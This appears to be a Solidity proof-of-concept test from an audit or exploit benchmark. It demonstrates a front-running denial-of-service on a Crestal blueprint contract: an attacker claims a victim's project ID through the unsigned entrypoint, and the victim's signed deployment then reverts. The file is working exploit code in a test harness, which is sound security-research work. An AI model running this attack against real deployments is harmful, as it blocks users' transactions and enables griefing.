// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_220_L04_r4 is ExhibitHarness {
    function _sign(uint256 pk, bytes32 pid, string memory proposal, string memory serverURL)
        private view returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _victim(victim);

        string memory proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";

        // Probe 1: victim's withSig deployment with a fresh projectId succeeds
        bytes32 pid1 = keccak256("project-1");
        bytes memory sig1 = _sign(pk, pid1, proposal, serverURL);
        bytes memory data1 = abi.encodeWithSelector(
            blueprint.createProjectIDAndDeploymentRequestWithSig.selector,
            pid1, proposal, serverURL, sig1
        );
        vm.prank(victim);
        bool okBefore = _probe("withSigDeployment", address(blueprint), data1);
        assertTrue(okBefore, "probe before failed");

        // Attack: attacker front-runs the victim's intended projectId via the non-sig entrypoint,
        // which sets projects[pid2].id != 0 and blocks the victim's withSig call (newProject modifier).
        bytes32 pid2 = keccak256("project-2");
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(pid2, proposal, serverURL);

        // Probe 2: victim's withSig deployment with pid2 now reverts
        bytes memory sig2 = _sign(pk, pid2, proposal, serverURL);
        bytes memory data2 = abi.encodeWithSelector(
            blueprint.createProjectIDAndDeploymentRequestWithSig.selector,
            pid2, proposal, serverURL, sig2
        );
        vm.prank(victim);
        bool okAfter = _probe("withSigDeployment", address(blueprint), data2);
        assertFalse(okAfter, "probe after should revert");
    }
}
